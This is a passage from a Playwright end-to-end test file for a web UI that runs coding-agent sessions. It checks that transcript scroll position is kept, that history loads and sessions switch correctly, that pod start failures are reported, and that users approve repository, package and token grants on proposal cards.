  const row = page.locator('[data-testid="transcript"] [data-seq]').filter({ hasText: /word word word/ });
  const end = async () => {
    const box = (await row.boundingBox())!;
    return box.y + box.height;
  };
  // The page the reader has reached for is on its way but held, so what they were looking at is still there.
  await page.request.post('/_mock/hold-history');
  await wheelUp(page);
  await expect(page.getByTestId('loading-earlier')).toBeVisible();
  const held = await end();

  await page.request.post('/_mock/release-history');
  await expect(userMessages(page).filter({ hasText: prompt })).toHaveCount(1);
  // Nothing of what went in above shows once it has settled (the rows off screen are laid out at a guess until they
  // come near): the words the reader was at are where they were, the message around them growing upwards instead.
  await expect.poll(async () => Math.abs((await end()) - held)).toBeLessThan(2);
});

test('the reader’s place holds when the row they are at is written to as the page comes in', { tag: '@scroll' }, async ({ page }) => {
  await page.setViewportSize({ width: 1000, height: 500 });
  const prompt = 'Write a long log with a tool call in sloppod';
  await createSession(page, prompt);
  await expect(page.getByText('The end.')).toBeVisible({ timeout: 20_000 });
  await page.reload();
  await expect(page.getByText('The end.')).toBeVisible();
  // The page that opens holds the latest of the log, which begins at the tool call: at the top of the chat, that row
  // is the reader's.
  await expect(userMessages(page).filter({ hasText: prompt })).toHaveCount(0);
  const row = page.locator('[data-testid="transcript"] [data-row-names^="tool:"]');
  await expect(row).toHaveCount(1);

  await page.request.post('/_mock/hold-history');
  await wheelUp(page);
  await expect(page.getByTestId('loading-earlier')).toBeVisible();
  await expect(row).toBeInViewport();

  // The tool goes on working while the page is on its way: the row is the same row, though the seq it ends at moves on.
  const was = await row.getAttribute('data-seq');
  await page.request.post('/_mock/update', {
    data: {
      sessionUpdate: 'tool_call_update',
      toolCallId: (await row.getAttribute('data-row-names'))!.split(' ')[0].replace('tool:', ''),
      status: 'in_progress',
    },
  });
  await expect.poll(async () => row.getAttribute('data-seq')).not.toBe(was);

  const end = async () => {
    const box = (await row.boundingBox())!;
    return box.y + box.height;
  };
  const held = await end();
  await page.request.post('/_mock/release-history');
  await expect(userMessages(page).filter({ hasText: prompt })).toHaveCount(1);
  // The page that went in above is all that moved the row, and the view was scrolled by as much: the reader's place is
  // where it was, the tool call's own update having been theirs to see rather than something to compensate for.
  await expect.poll(async () => Math.abs((await end()) - held)).toBeLessThan(2);
});

/**
 * Opens a session whose log is more than one page and whose latest page renders shorter than the view: one row, and
 * nothing to scroll. The turn is waited out first, so that what opens is the whole log's latest page.
 */
async function openUnscrollablePage(page: Page) {
  await page.setViewportSize({ width: 1000, height: 800 });
  const prompt = 'Write a short log with many tool updates in sloppod';
  await createSession(page, prompt);
  await expect(phase(page)).toHaveAttribute('data-phase', 'idle');
  await page.reload();
  await expect(page.locator('[data-testid="transcript"] [data-row-names]')).toHaveCount(1);
  await expect(userMessages(page).filter({ hasText: prompt })).toHaveCount(0);
  // The page fits the view: there is nothing to scroll, and so no scroll event for anything to be read from.
  expect(await page.getByTestId('transcript-scroller').evaluate((element) => element.scrollHeight <= element.clientHeight)).toBe(true);
  return prompt;
}

test('older history comes in when the page that opens cannot scroll', { tag: '@scroll' }, async ({ page }) => {
  const prompt = await openUnscrollablePage(page);

  // Asking to go up is what reaches the rest of the session, viewport or not.
  await page.getByTestId('transcript-scroller').hover();
  await page.mouse.wheel(0, -200);
  await expect(userMessages(page).filter({ hasText: prompt })).toHaveCount(1);
});

test('the reader’s place holds when the page before widens a fold they are at', { tag: '@scroll' }, async ({ page }) => {
  await page.setViewportSize({ width: 1000, height: 500 });
  const prompt = 'Write a long log with a run of tool calls in sloppod';
  await createSession(page, prompt);
  await expect(page.getByText('The end.')).toBeVisible({ timeout: 20_000 });
  await page.reload();
  await expect(page.getByText('The end.')).toBeVisible();
  await expect(userMessages(page).filter({ hasText: prompt })).toHaveCount(0);
  // The row at the top of what the reader has is the run of tool calls the page began in: one call of it, so far.
  const row = page.locator('[data-testid="transcript"] [data-row-names^="tool:"]');
  await expect(row).toHaveCount(1);
  const was = (await row.getAttribute('data-row-names'))!;
  expect(was.split(' ')).toHaveLength(1);

  await page.request.post('/_mock/hold-history');
  await wheelUp(page);
  await expect(page.getByTestId('loading-earlier')).toBeVisible();
  const end = async () => {
    const box = (await row.boundingBox())!;
    return box.y + box.height;
  };
  const held = await end();

  await page.request.post('/_mock/release-history');
  await expect(userMessages(page).filter({ hasText: prompt })).toHaveCount(1);
  // The run is one fold now, named by an older tool call than the reader's: the reader's call is in it still, so the row
  // was found, and what the page put above them is all that was scrolled past.
  await expect.poll(async () => (await row.getAttribute('data-row-names'))!.split(' ')).toContain(was);
  await expect.poll(async () => Math.abs((await end()) - held)).toBeLessThan(2);
});

/** A touch gesture on the chat: a finger down at `from`, moves to `to`, and up. */
async function swipe(page: Page, from: number, to: number) {
  await page.evaluate(
    ([from, to]) => {
      const scroller = document.querySelector('[data-testid="transcript-scroller"]')!;
      const at = (clientY: number) => new Touch({ identifier: 1, target: scroller, clientX: 40, clientY });
      const send = (type: string, touches: Touch[]) =>
        scroller.dispatchEvent(new TouchEvent(type, { bubbles: true, cancelable: true, touches, changedTouches: touches }));
      send('touchstart', [at(from)]);
      for (let step = 1; step <= 6; step++) send('touchmove', [at(from + ((to - from) * step) / 6)]);
      send('touchend', []);
    },
    [from, to],
  );
}

test('a swipe is read within the gesture it is part of', { tag: '@scroll' }, async ({ page }) => {
  const prompt = await openUnscrollablePage(page);
  // Not every browser lets a test make touch events to send, and there is nothing to check where it doesn't.
  test.skip(
    !(await page.evaluate(() => typeof Touch === 'function' && typeof TouchEvent === 'function')),
    'this browser has no touch events to send',
  );

  // Two swipes up, the second beginning lower down than the first one ended: neither asks for older history.
  await swipe(page, 600, 400);
  await swipe(page, 700, 500);
  await expect(userMessages(page).filter({ hasText: prompt })).toHaveCount(0);

  // A swipe down does.
  await swipe(page, 400, 700);
  await expect(userMessages(page).filter({ hasText: prompt })).toHaveCount(1);
});

test('older history comes in for a reader who only drags the scrollbar', { tag: '@scroll' }, async ({ page }) => {
  const prompt = await openLongHistory(page);
  const scroller = page.getByTestId('transcript-scroller');
  // The scrollbar is all they use: no wheel, no key, no touch, and no button to fall back on.
  await page.getByText('The end.').hover();
  await page.mouse.down();
  await scroller.evaluate((element) => element.scrollTo({ top: 0 }));
  await page.mouse.up();

  await expect(userMessages(page).filter({ hasText: prompt })).toHaveCount(1);
});

test('the start of the session is marked once nothing earlier is left', { tag: '@scroll' }, async ({ page }) => {
  const prompt = await openLongHistory(page);
  await expect(page.getByTestId('history-start')).toHaveCount(0);

  await wheelUp(page);
  await expect(userMessages(page).filter({ hasText: prompt })).toHaveCount(1);
  // Up to the top of what's now all of it: the marker is at the beginning, and nothing is asked for again.
  await page.mouse.wheel(0, -100_000);
  await expect(page.getByTestId('history-start')).toBeInViewport();
});

test('an earlier page that could not be loaded offers a retry', { tag: '@scroll' }, async ({ page }) => {
  const prompt = await openLongHistory(page);
  await page.request.post('/_mock/fail-history');

  await wheelUp(page);
  const failed = page.getByTestId('history-error');
  await expect(failed).toContainText("Couldn't load earlier messages");
  await expect(failed.getByRole('button', { name: 'Retry' })).toBeVisible();
  // Nothing retries by itself: the reader says when.
  await page.mouse.wheel(0, -500);
  await expect(userMessages(page).filter({ hasText: prompt })).toHaveCount(0);
  await expect(failed).toBeVisible();

  await failed.getByRole('button', { name: 'Retry' }).click();
  await expect(userMessages(page).filter({ hasText: prompt })).toHaveCount(1);
  await expect(failed).toHaveCount(0);
});

/**
 * Two sessions the UI has both opened, with the second on screen (#93): each is one the view keeps, so switching
 * between them with the session list is switching back to one the UI already has. Both are opened once, since
 * `createSession` starts from a fresh page and that would drop what the UI holds.
 */
async function twoSessionsOpen(page: Page) {
  const long = await createSession(page, 'Give me a long answer in sloppod');
  await expect(page.getByText('The end.')).toBeVisible({ timeout: 20_000 });
  const backoff = await createSession(page, 'Add backoff to the reconnect logic in sloppod');
  await finishTurn(page);

  // To the first and on to the second, both inside the app: each view is one the UI holds now, and the second is on
  // screen.
  const open = (id: string) => page.getByRole('navigation', { name: 'Sessions' }).locator(`a[href$="/sessions/${id}"]`);
  await open(long).click();
  await expect(page.getByText('The end.')).toBeVisible();
  await open(backoff).click();
  await expect(page.getByText(/Done\. The tests pass/)).toBeVisible();
  return { long, backoff, open };
}

test('switching back to a session the UI has shows its chat at once', { tag: '@scroll' }, async ({ page }) => {
  const { long, open } = await twoSessionsOpen(page);
  // The load that follows a switch is slow here, so a chat that came only from one wouldn't be there in time, and the
  // spinner would have shown long before it.
  await page.request.post('/_mock/slow-loads?for=2000');
  await open(long).click();
  await expect(page.getByText('The end.')).toBeVisible({ timeout: 800 });
  await expect(page.getByTestId('session-loading')).toHaveCount(0);
  await page.request.post('/_mock/slow-loads?for=0');
});

test('switching back catches up with what came in meanwhile', { tag: '@scroll' }, async ({ page }) => {
  const { long, open } = await twoSessionsOpen(page);
  // In the other session, the first one's agent carries on: its view isn't following, so it misses this, and the load
  // that follows the switch is what brings it.
  await page.request.delete('/_mock/loads');
  await page.request.post('/_mock/say?text=Meanwhile%20in%20the%20first.');
  await open(long).click();
  await expect(page.getByText('Meanwhile in the first.')).toBeVisible();
  // The view still had the session, so the load was sent only what came in meanwhile, not the page again (#449).
  const loads = await (await page.request.get('/_mock/loads')).json();
  expect(loads.at(-1)).toMatchObject({ session: long, resumed: true, updates: 1 });
});

test('switching back keeps the reader’s place in history they had read into', { tag: '@scroll' }, async ({ page }) => {
  const { long, backoff, open } = await twoSessionsOpen(page);
  await open(long).click();
  await expect(page.getByText('The end.')).toBeVisible();
  // The read position is reported a moment after the reader reads, and where the Unread bar goes follows it: waited for
  // here so that the bar is in the same place either side of the switch, and what's measured is the reader's place.
  await readPosition(page, long);

  // Read up into the page before the one it opened with (#485), where the reader leaves off: the row at the top of the
  // view is one of that older page's.
  await wheelUp(page);
  await expect(userMessages(page).filter({ hasText: 'long answer' })).toHaveCount(1);
  // The page landing above moves the scroll as it settles, so where the reader is is read once it has.
  await settledScroll(page);
  const shown = page.locator('[data-testid="transcript"] [data-row-names]').first();
  /** How far below the top of the chat the row sits: where the reader is, whatever the page around it does. */
  const held = () =>
    shown.evaluate((element) =>
      Math.round(element.getBoundingClientRect().top - element.closest('[data-testid="transcript-scroller"]')!.getBoundingClientRect().top),
    );
  const left = await held();

  await open(backoff).click();
  await expect(page.getByText(/Done\. The tests pass/)).toBeVisible();
  // Something for the catch-up to bring, and a load slow enough to look at the place before it lands.
  await page.request.post('/_mock/say?text=After%20the%20switch.');
  await page.request.post('/_mock/slow-loads?for=1500');
  await open(long).click();
  // Before it lands: the same row, from what the UI had.
  await expect(shown).toBeVisible({ timeout: 800 });
  // Within the height of what sits above the top row — the "Start of the session" marker and the Unread bar — whose
  // presence differs between being read and being read again. The place held is the reader's row, not the chrome.
  expect(Math.abs((await held()) - left)).toBeLessThan(60);
  // And once it has: the row is still there, in the same place, with what came in meanwhile under it — and the older
  // page it belongs to hasn't been dropped by the load.
  await expect(page.getByText('After the switch.')).toBeVisible();
  await expect(userMessages(page).filter({ hasText: 'long answer' })).toHaveCount(1);
  await expect.poll(async () => Math.abs((await held()) - left)).toBeLessThan(60);
  await page.request.post('/_mock/slow-loads?for=0');
});

test('switching back to a session that grew by more than a page keeps the whole conversation', { tag: '@scroll' }, async ({ page }) => {
  // Over two thousand messages to render: alone on a CI runner it takes half the timeout, beside three other workers more.
  test.slow();
  const { long, backoff, open } = await twoSessionsOpen(page);
  await open(long).click();
  await expect(page.getByText('The end.')).toBeVisible();

  // Away while more than a page of output arrives: the load on the way back covers the latest page only, and what lies
  // between that and what the view had is a run it has never seen. Left as it is, the conversation would show a hole —
  // and, since the view believes it has everything, one it could never fetch (#93).
  await open(backoff).click();
  await expect(page.getByText(/Done\. The tests pass/)).toBeVisible();
  // A run of messages in the session that's away, longer than the page a load replays, with the other session writing
  // in between: one sequence serves every session, so this session's numbers are not consecutive. The page is made
  // small for it: a run longer than the usual one is thousands of messages, slow enough to render to time out (#529).
  await page.request.post('/_mock/history-page?size=100');
  try {
    for (let part = 0; part < 3; part++) {
      await page.request.post(`/_mock/say?session=${long}&count=70&text=B${part}`);
      await page.request.post(`/_mock/say?session=${backoff}&count=12&text=Noise`);
    }

    await open(long).click();
    await expect(page.getByText('The end.')).toBeVisible();
    // The load lands with the latest page: waiting for the newest of what arrived means what's checked next is after it.
    await expect(agentMessages(page).filter({ hasText: 'B2 69' })).toBeAttached();
    // And the run between that page and what the view had is there: without it the conversation shows a hole, and one
    // this view could never fetch, since it believes it has everything older (its boundary says so).
    for (const said of ['B0 0', 'B0 69']) {
      await expect(agentMessages(page).filter({ hasText: said })).toBeAttached();
    }
    // And nothing the view already had was joined in again: with the sequences worked out from counts, the cached page
    // is re-added and its messages read twice.
    await expect(agentMessages(page).filter({ hasText: 'The end.' })).toHaveCount(1);
  } finally {
    await page.request.post('/_mock/history-page');
  }
});

test('switching back keeps the reader’s place', { tag: '@scroll' }, async ({ page }) => {
  const { long, backoff, open } = await twoSessionsOpen(page);
  await open(long).click();
  await expect(page.getByText('The end.')).toBeVisible();

  // Up into the long message, where the reader leaves off.
  await wheelBy(page, -600);
  const row = page.locator('[data-testid="transcript"] [data-row-names]').first();
  const left = (await row.boundingBox())!.y;

  // Away and back: the same row sits where they left it, and the chat was there to show them.
  await open(backoff).click();
  await expect(page.getByText(/Done\. The tests pass/)).toBeVisible();
  await open(long).click();
  await expect(page.getByText('The end.')).toBeVisible();
  await expect.poll(async () => Math.abs((await row.boundingBox())!.y - left)).toBeLessThan(2);
});

test('jumping to the latest in a session the UI has stops it holding the reader up the history', { tag: '@scroll' }, async ({ page }) => {
  const { long, backoff, open } = await twoSessionsOpen(page);
  await open(long).click();
  await expect(page.getByText('The end.')).toBeVisible();
  // Up the history, away, and back: the view holds the reader where they were while the session catches up (#93).
  await wheelBy(page, -600);
  await open(backoff).click();
  await expect(page.getByText(/Done\. The tests pass/)).toBeVisible();
  await open(long).click();
  await expect(page.getByText('The end.')).toBeVisible();
  await expect(page.getByRole('button', { name: 'Scroll to the latest message' })).toBeVisible();

  // Asked for the latest: what arrives after doesn't put them back up the history.
  await page.getByRole('button', { name: 'Scroll to the latest message' }).click();
  await page.request.post('/_mock/say?text=At%20the%20bottom%20now.');
  await expect(page.getByText('At the bottom now.')).toBeInViewport();
  await expect(page.getByText('The end.')).toBeInViewport();
});

test('sending a message in a session the UI has stops it holding the reader up the history', { tag: '@scroll' }, async ({ page }) => {
  const { long, backoff, open } = await twoSessionsOpen(page);
  await open(long).click();
  await expect(page.getByText('The end.')).toBeVisible();
  await wheelBy(page, -600);
  await open(backoff).click();
  await expect(page.getByText(/Done\. The tests pass/)).toBeVisible();
  await open(long).click();
  await expect(page.getByText('The end.')).toBeVisible();
  await expect(page.getByRole('button', { name: 'Scroll to the latest message' })).toBeVisible();

  // Sending takes the reader to the latest, and there they stay as the turn answers.
  await page.getByRole('textbox', { name: 'Prompt' }).fill('What about the caching layer?');
  await page.getByRole('textbox', { name: 'Prompt' }).press('Enter');
  await expect(userMessages(page).filter({ hasText: 'What about the caching layer?' })).toBeInViewport();
  await page.request.post('/_mock/say?text=Answered%20at%20the%20bottom.');
  await expect(page.getByText('Answered at the bottom.')).toBeInViewport();
});

test('says what the pod is doing while the agent starts, and why a start failed', async ({ page }) => {
  await createSession(page, 'failing start: fix the build in bo0tzz/sloppod');
  const activity = page.getByTestId('activity');
  await expect(activity).toHaveText('Cloning https://github.com/bo0tzz/sloppod.git…');

  // The failure is in the transcript, and the session says it's trying again.
  const failure = page.getByText("The session's pod couldn't start the agent");
  await expect(failure).toBeVisible();
  await expect(page.getByText('preparing the pod: git clone exited with status 128')).toBeVisible();
  await expect(activity).toHaveText('Starting the agent again…');

  // The next start works; the failure stays in the transcript.
  await expect(permissionCard(page)).toBeVisible({ timeout: 20_000 });
  await finishTurn(page);
  await expect(failure).toBeVisible();
});

test("a session whose pod can't be placed says why, then starts", async ({ page }) => {
  await createSession(page, 'no room: fix the build in bo0tzz/sloppod');
  const activity = page.getByTestId('activity');
  await expect(activity).toHaveText('Waiting for room (insufficient memory)…');
  await expect(permissionCard(page)).toBeVisible({ timeout: 20_000 });
  await finishTurn(page);
});

test('a message sent again after a reload runs once, even when it is older than the latest page', async ({ page }) => {
  await createSession(page, 'Write a long history in sloppod');
  await expect(page.getByText('The end.')).toBeVisible({ timeout: 20_000 });
  // Learn the id the page sends its next message under.
  let messageId = '';
  page.on('websocket', (socket) =>
    socket.on('framesent', ({ payload }) => {
      const message = JSON.parse(String(payload));
      if (message.method === 'session/prompt') messageId = message.params._meta.sloppod.messageId;
    }),
  );
  await page.reload();
  await expect(page.getByText('The end.')).toBeVisible();
  const again = 'Write a long history in sloppod, again';
  const box = page.getByRole('textbox', { name: 'Prompt' });
  await box.fill(again);
  await box.press('Enter');
  await expect(page.getByText('The end.')).toHaveCount(2, { timeout: 20_000 });
  expect(messageId).not.toBe('');

  // As if the page reloaded before the runtime confirmed it: by then it's older than the latest page.
  const id = page.url().split('/').pop()!;
  await page.evaluate(
    ([session, message, text]) =>
      localStorage.setItem(`sloppod.unconfirmed.${session}`, JSON.stringify([{ id: message, text }])),
    [id, messageId, again],
  );
  await page.reload();
  await expect(page.getByText('The end.')).toBeVisible();
  await page.waitForTimeout(500);
  // Not run again: the latest page still ends with its answer, and nothing new was sent to the agent.
  await expect(userMessages(page).filter({ hasText: again })).toHaveCount(0);
  await expect(page.getByTestId('activity')).toBeHidden();
});

test('runs a session without a repository', async ({ page }) => {
  const prompt = 'Explain what the runtime does';
  await createSession(page, prompt);
  await expect(page.getByTestId('session-subtitle')).toHaveText('No repository');
  await permissionCard(page).getByRole('button', { name: 'Allow', exact: true }).click();
  await expect(agentMessages(page).filter({ hasText: 'This session has no repository' })).toBeVisible();
  await expect(page.getByTestId('proposal-card')).toHaveCount(0);

  const row = page.getByTestId('session-row').filter({ hasText: prompt });
  await expect(row).toBeVisible();
  await expect(row).not.toContainText('bo0tzz/');
});

test('approves a repository access request', async ({ page }) => {
  await createSession(page, 'Please request a repository for this');
  await expect(page.getByTestId('session-subtitle')).toHaveText('No repository');

  const card = page.getByTestId('proposal-card');
  await expect(card).toHaveAttribute('data-kind', 'sloppod.repo.grant');
  await expect(card).toContainText('Write access to immich-app/static-pages');
  // Decided on the card itself; there's nothing more to review.
  await expect(card.getByRole('button', { name: 'Review' })).toHaveCount(0);
  await expect(card.getByTestId('proposal-reason')).toContainText('this session has none yet');
  await card.getByRole('button', { name: 'Grant write', exact: true }).click();
  await expect(card).toBeHidden();
  await expect(page.getByRole('dialog')).toHaveCount(0);

  // The session now has the repository, and sloppod's notice shows as a notice, not a user message.
  await expect(page.getByTestId('session-subtitle')).toHaveText('immich-app/static-pages');
  await expect(page.getByTestId('system-notice')).toContainText('You now have write access to immich-app/static-pages');
  await expect(userMessages(page)).toHaveCount(1);
  await expect(agentMessages(page).filter({ hasText: 'I can push to immich-app/static-pages now' })).toBeVisible();
});

test('approves a grant request on its card, without the expiry it asked for', async ({ page }) => {
  await createSession(page, 'Please ask for packages');
  const card = page.getByTestId('proposal-card');
  await expect(card).toHaveAttribute('data-kind', 'sloppod.grant.request');
  await expect(card.getByTestId('proposal-card-title')).toHaveText('Grant packages');
  await expect(card.getByRole('button', { name: 'Review' })).toHaveCount(0);
  await expect(card.getByTestId('proposal-reason')).toContainText("registry.npmjs.org doesn't resolve");
  await expect(card.getByTestId('proposal-grant-description')).toHaveText('Package registries and tool downloads.');
  await card.getByTestId('proposal-grant-expiry').getByRole('checkbox').check();
  const approving = page.waitForRequest((request) => request.url().endsWith('/approve'));
  await card.getByRole('button', { name: 'Grant', exact: true }).click();
  expect((await approving).postDataJSON()).toMatchObject({ expires_at: null });
  await expect(card).toBeHidden();
  await expect(page.getByTestId('system-notice')).toContainText('This session now has packages');
});

test('approves a request to act as the user, with the token they pick', async ({ page }) => {
  const add = async (name: string) =>
    (await (
      await page.request.post('/api/v1/credentials', {
        data: { kind: 'github-user', name, secret: `github_pat_${name}`, config: {} },
      })
    ).json()) as { id: string };
  // The mock's "work" token is bo0tzz-work's; the other is bo0tzz's.
  const work = await add('work');
  const personal = await add('personal');
  try {
    await createSession(page, 'Act as me on bo0tzz/dotfiles');
    const card = page.getByTestId('proposal-card');
    await expect(card).toHaveAttribute('data-kind', 'sloppod.repo.act_as_owner');
    await expect(card).toContainText("sloppod's GitHub App isn't installed there.");
    // The agent's suggestion is the first token that reaches it; the user picks the other, and the card follows.
    await expect(card.getByTestId('proposal-card-title')).toHaveText('Act as bo0tzz-work on bo0tzz/dotfiles');
    await expect(card).toContainText('act on bo0tzz/dotfiles as bo0tzz-work, with your own GitHub token');
    await card.getByTestId('proposal-token').getByRole('combobox').click();
    await page.getByRole('option', { name: 'bo0tzz (personal)' }).click();
    await expect(card.getByTestId('proposal-card-title')).toHaveText('Act as bo0tzz on bo0tzz/dotfiles');
    await expect(card).toContainText('act on bo0tzz/dotfiles as bo0tzz, with your own GitHub token');
    const approving = page.waitForRequest((request) => request.url().endsWith('/approve'));
    await card.getByRole('button', { name: 'Act as you', exact: true }).click();
    expect((await approving).postDataJSON()).toEqual({ credential: personal.id });
    await expect(card).toBeHidden();
    // Who it acted as stays on the proposal once it's carried out.
    await page.getByRole('button', { name: 'Proposals' }).click();
    await expect(page.getByRole('dialog').getByTestId('proposal-card-title')).toHaveText('Act as bo0tzz on bo0tzz/dotfiles');
    await page.keyboard.press('Escape');
    await expect(page.getByTestId('system-notice')).toContainText('On bo0tzz/dotfiles you now act as bo0tzz.');

    await (await sessionDetails(page)).getByRole('button', { name: 'Manage grants' }).click();
    await expect(page.getByTestId('grants').getByTestId('grant-repo')).toContainText('as bo0tzz');
  } finally {
    for (const { id } of [work, personal]) await page.request.delete(`/api/v1/credentials/${id}`);
  }
});

// The mock is shared by the other tests, which expect no GitHub account.
async function deleteGitHubTokens(page: Page) {
  const credentials: { id: string; kind: string }[] = await (await page.request.get('/api/v1/credentials')).json();
  for (const credential of credentials.filter((entry) => entry.kind === 'github-user')) {
    await page.request.delete(`/api/v1/credentials/${credential.id}`);
  }
}

/** Connects a Forgejo for one test, as a bot of the user's or as them. */
async function addForgejo(page: Page, account: 'bot' | 'personal', name: string, secret = 'forgejo-token') {
  const added = await page.request.post('/api/v1/credentials', {
    data: { kind: 'forgejo', name, secret, config: { url: 'https://git.example.com', account } },
  });
  expect(added.status()).toBe(201);
  const { id } = (await added.json()) as { id: string };
  return { id, remove: () => page.request.delete(`/api/v1/credentials/${id}`) };
}

async function openNewSession(page: Page) {
  await page.goto('/');
  await page.getByRole('link', { name: 'New session' }).click();
  await expect(page).toHaveURL(/\/new$/);
}

test('the new-session page suggests a starting set, and sends the one the user edited', async ({ page }) => {
  await openNewSession(page);
  const card = page.getByTestId('starting-card');
  // The empty draft is suggested at once; it says what can be chosen.
  await expect(card).toBeVisible();
  for (const capability of ['github', 'packages', 'web:read']) {
    await expect(card.getByTestId(`capability-${capability}`).getByRole('checkbox')).toBeChecked();
  }
  // Docs come with every session, so there's nothing to choose.
  await expect(card.getByTestId('capability-docs')).toHaveCount(0);
  // Each says what it gives, and nothing claims to be matched from a message that isn't there yet.
  await expect(card.getByTestId('capability-github').getByTestId('capability-description')).toContainText('GitHub');
  await expect(card.getByTestId('capability-packages').getByTestId('capability-description')).toContainText('Package registries');
  await expect(card.getByTestId('starting-source')).toHaveText('');

  const box = page.getByRole('textbox', { name: 'Prompt' });
  await box.fill('Fix the build in bo0tzz/sloppod');
  // The agent names the session once it knows the task, so the title is left to the user.
  const title = card.getByRole('textbox', { name: 'Title' });
  await expect(title).toHaveValue('');
  await expect(card.getByTestId('starting-repo').getByRole('combobox', { name: 'Repository' })).toHaveValue('bo0tzz/sloppod');
  await expect(card.getByTestId('starting-source')).toHaveText('Added bo0tzz/sloppod, named in your message');
  // The rows' own "Repository" labels say what they are: no "Repositories" heading above them (#292).
  await expect(card.getByText('Repositories', { exact: true })).toHaveCount(0);

  // What the user changes stays, whatever a later suggestion says; the rest follows it.
  await title.fill('Mend the build');
  await card.getByTestId('capability-packages').getByRole('checkbox').click();
  await expect(card.getByTestId('capability-packages').getByRole('checkbox')).not.toBeChecked();
  await box.fill('Fix the build in bo0tzz/memini');
  await expect(card.getByTestId('starting-repo').getByRole('combobox', { name: 'Repository' })).toHaveValue('bo0tzz/memini');
  await expect(title).toHaveValue('Mend the build');
  await expect(card.getByTestId('capability-packages').getByRole('checkbox')).not.toBeChecked();

  await box.press('Enter');
  await expect(page).toHaveURL(/\/sessions\/[0-9a-f-]+$/);
  await expect(page.getByTestId('session-title')).toHaveText('Mend the build');
  await expect(page.getByTestId('session-subtitle')).toHaveText('bo0tzz/memini');
  await (await sessionDetails(page)).getByRole('button', { name: 'Manage grants' }).click();
  const grants = page.getByTestId('grants');
  await expect(grants.getByTestId('grant-docs')).toBeVisible();
  await expect(grants.getByTestId('grant-packages')).toHaveCount(0);
});

test("a session starts acting as one of the user's GitHub tokens on its repository", async ({ page }) => {
  await page.request.post('/api/v1/credentials', {
    data: { kind: 'github-user', name: 'mine', secret: 'github_pat_x', config: {} },
  });
  try {
    await openNewSession(page);
    const card = page.getByTestId('starting-card');
    const box = page.getByRole('textbox', { name: 'Prompt' });
    await box.fill('Fix the build in bo0tzz/sloppod');
    const row = card.getByTestId('starting-repo');
    // The suggestion picks the repository, never a token: it acts as the App until the user says otherwise.
    await expect(row.getByRole('combobox', { name: 'Act as' })).toContainText('The GitHub App');
    await expect(row.getByRole('combobox', { name: 'Repository' })).toHaveValue('bo0tzz/sloppod');
    await row.getByRole('combobox', { name: 'Act as' }).click();
    await page.getByRole('option', { name: 'bo0tzz (mine)' }).click();
    await expect(card.getByText('What the session pushes there is attributed to that person.')).toBeVisible();
    // What the token reaches is offered, and a repository from the App's list that it doesn't isn't. What it can push
    // to comes first, and the rest is marked (#352).
    await row.getByRole('combobox', { name: 'Repository' }).click();
    await expect(page.getByTestId('repo-options').getByRole('option')).toHaveText(['bo0tzz/dotfiles', 'bo0tzz/sloppod (read-only)']);
    await expect(page.getByRole('option', { name: 'bo0tzz/memini' })).toHaveCount(0);
    await page.getByRole('option', { name: 'bo0tzz/dotfiles' }).click();

    await box.press('Enter');
    await expect(page).toHaveURL(/\/sessions\/[0-9a-f-]+$/);
    await expect(page.getByTestId('session-subtitle')).toHaveText('bo0tzz/dotfiles');
    await (await sessionDetails(page)).getByRole('button', { name: 'Manage grants' }).click();
    await expect(page.getByTestId('grants').getByTestId('grant-repo')).toContainText('as bo0tzz');
    // GitHub comes with a repository, whether or not it was ticked.
    await expect(page.getByTestId('grants').getByTestId('grant-github')).toBeVisible();
  } finally {
    await deleteGitHubTokens(page);
  }
});

test("a repository a bot of the user's reaches on a Forgejo is suggested as the bot, and one of theirs never is (ADR 40)", async ({ page }) => {
  const mine = await addForgejo(page, 'personal', 'me');
  try {
    await openNewSession(page);
    const card = page.getByTestId('starting-card');
    const box = page.getByRole('textbox', { name: 'Prompt' });
    const row = card.getByTestId('starting-repo');
    await box.fill('Fix the build in git.example.com/forge/tools');
    await expect(card.getByTestId('starting-source')).toBeEmpty();
    await expect(row).toHaveCount(0);

    const bot = await addForgejo(page, 'bot', 'robots');
    try {
      await page.reload();
      await box.fill('Fix the build in git.example.com/forge/tools, please');
      await expect(row.getByRole('combobox', { name: 'Act as' })).toContainText('sloppod-bot @ git.example.com (bot, robots)');
      await expect(row.getByRole('combobox', { name: 'Repository' })).toHaveValue('git.example.com/forge/tools');
      await expect(card.getByText('What the session pushes there is attributed to that bot.')).toBeVisible();

      // Saved as a preset, it says who acts there.
      await page.getByTestId('save-preset').click();
      await expect(page.getByTestId('preset-grants')).toContainText('git.example.com/forge/tools, as sloppod-bot @ git.example.com (bot, robots)');
      await page.keyboard.press('Escape');

      await box.press('Enter');
      await expect(page).toHaveURL(/\/sessions\/[0-9a-f-]+$/);
      await expect(page.getByTestId('session-subtitle')).toHaveText('git.example.com/forge/tools');
      await (await sessionDetails(page)).getByRole('button', { name: 'Manage grants' }).click();
      await expect(page.getByTestId('grants').getByTestId('grant-repo')).toContainText("as sloppod-bot (the user's bot on git.example.com)");
    } finally {
      await bot.remove();
    }
  } finally {
    await mine.remove();
  }
});

test("the card starts a session with one of the user's own capabilities, and with more than one repository", async ({ page }) => {
  const made: { id: string } = await (
    await page.request.post('/api/v1/capabilities', {
      data: { name: 'victorialogs', description: "Search the cluster's logs", mcp_url: 'https://logs.example.com/mcp' },
    })
  ).json();
  try {
    await openNewSession(page);
    const card = page.getByTestId('starting-card');
    const own = card.getByTestId('capability-victorialogs').getByRole('checkbox');
    // It's offered, and is never in a suggestion.
    await expect(own).not.toBeChecked();
    await page.getByRole('textbox', { name: 'Prompt' }).fill('Fix the build in bo0tzz/sloppod');
    await expect(card.getByTestId('starting-repo').getByRole('combobox', { name: 'Repository' })).toHaveValue('bo0tzz/sloppod');
    await expect(own).not.toBeChecked();
    await own.click();
    // A second repository, from the App's list less the one the first has.
    await card.getByRole('button', { name: 'Add repository' }).click();
    await card.getByTestId('starting-repo').nth(1).getByRole('combobox', { name: 'Repository' }).click();
    await expect(page.getByRole('option', { name: 'bo0tzz/sloppod' })).toHaveCount(0);
    await page.getByRole('option', { name: 'bo0tzz/memini' }).click();

    await page.getByRole('textbox', { name: 'Prompt' }).press('Enter');
    await expect(page).toHaveURL(/\/sessions\/[0-9a-f-]+$/);
    await expect(page.getByTestId('session-subtitle')).toHaveText('bo0tzz/sloppod');
    await (await sessionDetails(page)).getByRole('button', { name: 'Manage grants' }).click();
    const grants = page.getByTestId('grants');
    await expect(grants.getByTestId('grant-victorialogs')).toContainText("Search the cluster's logs");
    await expect(grants.getByTestId('grant-repo')).toHaveCount(2);
  } finally {
    await page.request.delete(`/api/v1/capabilities/${made.id}`);
  }
